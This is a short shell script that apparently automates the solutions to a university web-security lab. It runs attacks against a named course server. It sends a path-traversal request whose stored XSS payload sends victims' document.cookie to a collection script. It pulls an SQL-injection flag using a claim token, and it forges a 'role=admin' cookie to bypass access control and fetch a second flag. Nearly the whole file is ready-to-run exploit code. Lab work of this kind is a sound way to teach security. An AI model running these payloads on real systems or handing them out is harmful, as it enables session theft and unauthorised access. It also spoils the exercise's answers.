#!/bin/sh 

read -rp "Enter your student ID: " S_ID
S_ID=$(echo "${S_ID}" | tr -d '[:space:]')

echo "Your student ID is ${S_ID}(for debugging)"

# 1 & 3b
curl --path-as-is "https://mango.cp.eng.chula.ac.th/cgi-bin/.%2e/.%2e/.%2e/.%2e/register/register.sh?student_id=${S_ID}&notes=<script>fetch(%22/cgi-bin/collect.sh?who=${S_ID}%26c=%22%2BencodeURIComponent(document.cookie))</script>"
echo "Wait for about 1 hour, then check /cgi-bin/collect.sh. It will display from=127.0.0.1 and who=<your student id>."

# 2
FLAG_SQL=$(curl -s "https://mango.cp.eng.chula.ac.th/cgi-bin/search.sh?sid=${S_ID}&claim=c0ffee-un10ck-2026" | grep -o 'SQLI{[^}]*}')
echo "Your #2 SQL injection: ${FLAG_SQL}"

# 3a
FLAG_BAC=$(curl -s -b "role=admin" "https://mango.cp.eng.chula.ac.th/cgi-bin/admin.sh?sid=${S_ID}" | grep -o 'BAC{[^}]*}')
echo "Your #3a BAC: ${FLAG_BAC}"